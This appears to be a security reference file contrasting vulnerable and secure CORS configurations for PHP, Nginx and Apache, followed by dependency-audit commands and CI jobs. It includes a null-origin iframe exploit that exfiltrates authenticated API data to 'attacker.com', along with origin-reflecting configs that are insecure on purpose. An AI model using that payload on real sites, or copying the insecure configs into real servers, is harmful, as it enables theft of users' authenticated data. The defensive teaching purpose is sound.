<!-- SPDX-License-Identifier: CC-BY-SA-4.0 -->
<!-- SPDX-FileCopyrightText: Lufox Digital GmbH -->

# Frontend Security — CORS Server Configs and Dependency CI

Server-side configurations for `frontend-security.md` §5 (CORS) and §6
(JavaScript dependencies). Open when auditing server config or CI; the
criteria and detection patterns live in the main reference.

## CORS: Vulnerable Configurations

All three reflect any `Origin` back with credentials — equivalent to
allowing every origin to read authenticated responses.

```php
<?php // PHP
header('Access-Control-Allow-Origin: ' . $_SERVER['HTTP_ORIGIN']);
header('Access-Control-Allow-Credentials: true');
header('Access-Control-Allow-Methods: GET, POST, OPTIONS');
```

```nginx
# Nginx
location /api/ {
    if ($http_origin) {
        add_header 'Access-Control-Allow-Origin' $http_origin;
        add_header 'Access-Control-Allow-Credentials' 'true';
    }
}
```

```apache
# Apache
<IfModule mod_headers.c>
    SetEnvIf Origin ".*" ORIGIN=$0
    Header set Access-Control-Allow-Origin "%{ORIGIN}e"
    Header set Access-Control-Allow-Credentials "true"
</IfModule>
```

Null-origin exploitation (server whitelists `null`): a sandboxed iframe
sends `Origin: null` with credentials and exfiltrates the response.

```html
<iframe sandbox="allow-scripts" srcdoc="
  <script>
    fetch('https://victim.com/api/user', { credentials: 'include' })
      .then(r => r.json())
      .then(data => { new Image().src =
        'https://attacker.com/steal?d=' + JSON.stringify(data); });
  </script>"></iframe>
```

## CORS: Secure Configurations

Strict allowlist; credentials, methods and headers only for allowlisted
origins; `Vary: Origin` prevents cache poisoning. The PHP example answers
preflights without CORS headers for unknown origins (the browser then
blocks the request) and 403 when no `Origin` is sent.

```php
<?php // PHP
$allowedOrigins = ['https://app.example.com', 'https://admin.example.com'];
$origin = $_SERVER['HTTP_ORIGIN'] ?? '';
if (in_array($origin, $allowedOrigins, true)) {
    header('Access-Control-Allow-Origin: ' . $origin);
    header('Access-Control-Allow-Credentials: true');
    header('Access-Control-Allow-Methods: GET, POST, OPTIONS');
    header('Access-Control-Allow-Headers: Content-Type, Authorization');
    header('Access-Control-Max-Age: 86400');
    header('Vary: Origin');
}
if ($_SERVER['REQUEST_METHOD'] === 'OPTIONS') {
    http_response_code($origin ? 204 : 403);
    exit;
}
```

```nginx
# Nginx: allowlist via map
map $http_origin $cors_origin {
    default "";
    "https://app.example.com" $http_origin;
    "https://admin.example.com" $http_origin;
}
location /api/ {
    if ($cors_origin) {
        add_header 'Access-Control-Allow-Origin' $cors_origin always;
        add_header 'Access-Control-Allow-Credentials' 'true' always;
        add_header 'Access-Control-Allow-Methods' 'GET, POST, OPTIONS' always;
        add_header 'Access-Control-Allow-Headers' 'Content-Type, Authorization' always;
        add_header 'Vary' 'Origin' always;
    }
    if ($request_method = 'OPTIONS') {
        add_header 'Access-Control-Max-Age' 86400;
        add_header 'Content-Length' 0;
        return 204;
    }
}
```

```apache
# Apache
<IfModule mod_headers.c>
    SetEnvIf Origin "^https://(app|admin)\.example\.com$" ORIGIN=$0
    Header set Access-Control-Allow-Origin "%{ORIGIN}e" env=ORIGIN
    Header set Access-Control-Allow-Credentials "true" env=ORIGIN
    Header set Access-Control-Allow-Methods "GET, POST, OPTIONS" env=ORIGIN
    Header set Vary "Origin"
</IfModule>
```

## Dependency Auditing and CI

```bash
npm audit                     # --production: production deps only
npm audit fix                 # --force: major bumps, review changes
yarn audit                    # v1; --level critical
yarn npm audit                # v2+/berry
pnpm audit                    # --production
```

Lock-file-strict installs in CI (fail if lock file out of sync; never plain
`npm install` / `yarn install`, which can resolve unexpected versions):

```bash
npm ci
yarn install --frozen-lockfile   # yarn v1
yarn install --immutable         # yarn v2+
```

```yaml
# GitHub Actions
name: Security Audit
on: [push, pull_request]
jobs:
  audit:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - uses: actions/setup-node@v4
        with: { node-version: '20' }
      - run: npm ci
      - run: npm audit --audit-level=high
      - uses: SocketDev/socket-security-action@v1
```

```yaml
# GitLab CI
dependency_audit:
  stage: test
  image: node:20
  script:
    - npm ci
    - npm audit --audit-level=high
  allow_failure: false
```
